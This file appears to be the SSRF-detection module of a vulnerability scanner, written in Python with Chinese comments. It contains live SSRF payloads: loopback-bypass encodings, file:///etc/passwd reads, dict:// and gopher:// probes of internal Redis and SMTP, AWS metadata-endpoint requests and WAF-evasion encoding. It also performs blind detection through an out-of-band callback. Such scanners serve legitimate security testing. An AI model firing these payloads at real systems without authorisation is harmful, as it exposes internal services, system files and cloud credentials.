"""SSRF服务端请求伪造检测POC"""

import urllib.parse

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class SSRFPOC(BasePOC):
    tags = ["ssrf"]
    name = "服务端请求伪造(SSRF)"
    severity = SEVERITY_HIGH
    category = "Web安全漏洞"

    # 常见触发SSRF的参数名
    GET_PARAMS = [
        "url", "path", "redirect", "next", "return", "callback",
        "dest", "uri", "source", "target", "link", "file", "api",
        "domain", "page", "feed", "host", "port", "to", "out",
        "view", "dir", "show", "navigation", "open", "file_include",
    ]

    # 常见易受SSRF攻击的端点（端点级探测）
    SSRF_ENDPOINTS = [
        "/fetch", "/api/fetch", "/proxy", "/api/proxy",
        "/preview", "/api/preview", "/read", "/api/read",
        "/import", "/api/import", "/export", "/api/export",
        "/webhook", "/api/webhook", "/callback", "/api/callback",
    ]

    # (payload, 协议级独有指纹列表, 描述)
    # 指纹必须是协议握手/响应特有字符串，不可能出现在普通HTML页面中
    PAYLOADS = [
        # 127.0.0.1 绕过变体（十六进制、十进制、DNS 解析等）
        ("http://0x7f000001", ["SSH-2.0", "redis_version"], "十六进制IP绕过(0x7f000001)"),
        ("http://2130706433", ["SSH-2.0", "redis_version"], "十进制IP绕过(2130706433)"),
        ("http://127.1", ["SSH-2.0", "redis_version"], "省略格式IP绕过(127.1)"),
        ("http://[::1]", ["SSH-2.0", "redis_version"], "IPv6回环绕过([::1])"),
        ("http://0.0.0.0", ["SSH-2.0", "redis_version"], "0.0.0.0绕过"),
        ("http://127.0.0.1.nip.io", ["SSH-2.0", "redis_version"], "DNS解析绕过(nip.io)"),
        ("http://localtest.me", ["SSH-2.0", "redis_version"], "DNS解析绕过(localtest.me)"),
        ("file:///etc/passwd", ["root:x:0:0", "root:$"], "file协议读取/etc/passwd"),
        ("dict://127.0.0.1:6379/info", ["redis_version", "connected_clients"], "DICT协议Redis"),
        ("gopher://127.0.0.1:25/_", ["220 ", "SMTP"], "Gopher协议SMTP"),
        # SSH协议指纹（HTTP请求到22端口，SSH会返回协议头）
        ("http://127.0.0.1:22", ["SSH-2.0", "SSH-1.99"], "SSH服务探测(22端口)"),
        ("http://localhost:22", ["SSH-2.0", "SSH-1.99"], "SSH服务探测localhost"),
        # Redis协议指纹（DICT协议或HTTP连接到6379，Redis返回-ERR）
        ("http://127.0.0.1:6379", ["-ERR", "redis_version", "-NOAUTH"], "Redis服务探测(6379端口)"),
        ("dict://127.0.0.1:6379/info", ["redis_version", "connected_clients", "used_memory"], "Redis DICT协议"),
        # MySQL协议指纹（MySQL握手包以0x15开头，后面跟"mysql_native_password"）
        ("http://127.0.0.1:3306", ["mysql_native_password", "caching_sha2_password", "\x15\x00\x00\x00\x0a"], "MySQL服务探测(3306端口)"),
        # FTP协议指纹
        ("ftp://127.0.0.1:21", ["220 ", "FTP", "530 "], "FTP服务探测(21端口)"),
        # MongoDB协议指纹
        ("http://127.0.0.1:27017", ['"ismaster"', '"ok"', "MongoDB"], "MongoDB服务探测(27017端口)"),
        # AWS/阿里云 metadata（HTTP请求，返回实例信息）
        ("http://169.254.169.254/latest/meta-data/", ["instance-id", "ami-id", "local-hostname", "instance-type"], "AWS元数据服务"),
        # 内网常见服务（有明确协议特征）
        ("http://127.0.0.1:9000/version", ["Portainer", "Docker"], "Portainer服务探测"),
        ("http://127.0.0.1:9090/metrics", ["HELP", "TYPE", "prometheus"], "Prometheus服务探测"),
        ("http://127.0.0.1:8086/query", ["InfluxDB", "X-Influxdb"], "InfluxDB服务探测"),
        ("http://127.0.0.1:11211", ["STAT ", "VERSION "], "Memcached服务探测(11211端口)"),
        ("http://127.0.0.1:8000", ["GitLab", "gitlab"], "GitLab服务探测"),
        ("http://127.0.0.1:5000", ["Docker Registry", "docker"], "Docker Registry探测"),
    ]

        # 常见HTTP响应关键词，不能作为指纹（太泛）
    EXCLUDE_FINGERPRINTS = {"html", "body", "HTTP", "200", "404", "head", "title", "div", "span", "-ERR"}

    # 要求同时匹配的指纹数量（避免单一短字符串误报）
    MIN_FINGERPRINT_MATCH = 2

    async def check(self):
        """
        SSRF检测逻辑：
        1. 先取基线响应（正常请求目标URL）
        2. 对每个参数+Payload，检查响应中是否包含协议级独有指纹
        3. 指纹必须在基线中不存在，且响应与基线明显不同
        4. 只报有明确协议特征的SSRF，避免误报
        """
        # 取基线响应
        base_resp = await self.http.get(self.target.url)
        if not base_resp:
            return None
        base_text = base_resp.get("text", "")
        base_status = base_resp.get("status", 0)
        base_ct = base_resp.get("headers", {}).get("content-type", "")

        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for payload, fingerprints, desc in self.PAYLOADS:
                try:
                    for variant in self.encode_payload(payload):
                        _ghost_payloads.append((variant, fingerprints, f"Ghost Bits {desc}"))
                except Exception:
                    pass
        all_payloads = list(self.PAYLOADS) + _ghost_payloads

        for param in self.get_params(self.GET_PARAMS):
            for payload, fingerprints, desc in all_payloads:
                test_url = f"{self.target.url}?{param}={urllib.parse.quote(payload)}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)
                ct = resp.get("headers", {}).get("content-type", "")

                # 响应与基线完全相同 → 目标忽略了该参数，未触发SSRF
                if status == base_status and len(text) > 0 and text == base_text:
                    continue

                # 检查是否命中足够多的协议级独有指纹（避免单一短字符串误报）
                matched_fps = []
                for fp in fingerprints:
                    # 跳过过于通用的指纹
                    if fp in self.EXCLUDE_FINGERPRINTS:
                        continue
                    # 指纹长度至少3个字符，且不在基线中
                    if len(fp) >= 3 and fp.lower() in text.lower() and fp.lower() not in base_text.lower():
                        matched_fps.append(fp)

                # 要求至少匹配 MIN_FINGERPRINT_MATCH 个指纹，才认定存在SSRF
                if len(matched_fps) >= self.MIN_FINGERPRINT_MATCH:
                    # 额外校验：响应长度与基线差异明显，或状态码/内容类型不同
                    len_diff = abs(len(text) - len(base_text))
                    ct_changed = ct != base_ct and base_ct != ""
                    status_diff = status != base_status

                    if len_diff > max(len(base_text) * 0.05, 20) or ct_changed or status_diff:
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 存在SSRF漏洞 ({desc})",
                            evidence=f"Payload: {payload}\n"
                                     f"响应包含协议指纹: {', '.join(matched_fps[:5])}\n"
                                     f"匹配指纹数: {len(matched_fps)}/{len(fingerprints)}\n"
                                     f"基线长度: {len(base_text)}, 响应长度: {len(text)}, 差异: {len_diff}\n"
                                     f"基线状态: {base_status}, 响应状态: {status}\n"
                                     f"基线Content-Type: {base_ct}, 响应Content-Type: {ct}",
                            solution="严格校验用户传入的URL，使用白名单限制可访问的协议和域名；"
                                     "对内网IP段进行访问控制；禁止URL参数指向内网地址"
                        ))
                        return True

        # ========== 端点级 SSRF 探测 ==========
        for endpoint in self.SSRF_ENDPOINTS:
            test_url = self._build_url(endpoint)
            try:
                resp = await self.http.get(test_url)
                if not resp or resp.get("status", 0) == 404:
                    continue
                # 端点存在，用前几个 payload 测试
                for payload, fingerprints, desc in all_payloads[:8]:
                    param_url = f"{test_url}?url={urllib.parse.quote(payload)}"
                    try:
                        resp2 = await self.http.get(param_url, timeout=5)
                        if not resp2:
                            continue
                        text = resp2.get("text", "")
                        matched = [fp for fp in fingerprints
                                   if len(fp) >= 3 and fp.lower() in text.lower()
                                   and fp.lower() not in base_text.lower()]
                        if len(matched) >= self.MIN_FINGERPRINT_MATCH:
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描", name=self.name, severity=self.severity,
                                target=param_url,
                                detail=f"端点 {endpoint} 存在SSRF漏洞 ({desc})",
                                evidence=f"Payload: {payload}\n响应包含协议指纹: {', '.join(matched[:5])}",
                                solution="严格校验用户传入的URL，使用白名单限制可访问的协议和域名"
                            ))
                            return True
                    except Exception:
                        continue
            except Exception:
                continue

        # ========== OOB 盲 SSRF 检测 ==========
        if self.http.oob:
            return await self._check_oob(base_text, base_status, base_ct)

        return None

    async def _check_oob(self, base_text: str, base_status: int, base_ct: str):
        """使用 OOB 反连平台检测盲 SSRF"""
        oob = self.http.oob
        token = oob.generate_token(prefix="ssrf")
        await oob.register(token, ttl=120)

        oob_url = oob.get_http_url(token)
        self.logger.log(f"[SSRF] OOB 盲检测: token={token}")

        for param in self.get_params(self.GET_PARAMS):
            # GET 方式发送 OOB URL
            test_url = f"{self.target.url}?{param}={urllib.parse.quote(oob_url)}"
            try:
                await self.http.get(test_url)
            except Exception:
                pass

            # POST 方式发送 OOB URL（JSON / form）
            try:
                await self.http.post(self.target.url, json={param: oob_url})
            except Exception:
                pass
            try:
                await self.http.post(self.target.url, data={param: oob_url})
            except Exception:
                pass

        # 轮询等待回调（最多30秒）
        self.logger.log("[SSRF] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描", name=f"{self.name}(OOB盲检测)", severity=self.severity,
                target=self.target.url,
                detail="目标存在盲 SSRF 漏洞（OOB 反连确认）",
                evidence=f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                         f"命中 {entry.hit_count} 次。Token: {token}\n"
                         f"说明目标服务器能主动发起外部 HTTP 请求，"
                         f"存在 SSRF 或类似的出站请求滥用漏洞。",
                solution="严格校验用户传入的URL，使用白名单限制可访问的协议和域名；"
                         "对内网IP段进行访问控制；禁止URL参数指向内网地址"
            ))
            return True
        else:
            self.logger.log("[SSRF] OOB 未收到回调（盲 SSRF 未触发）")
            return None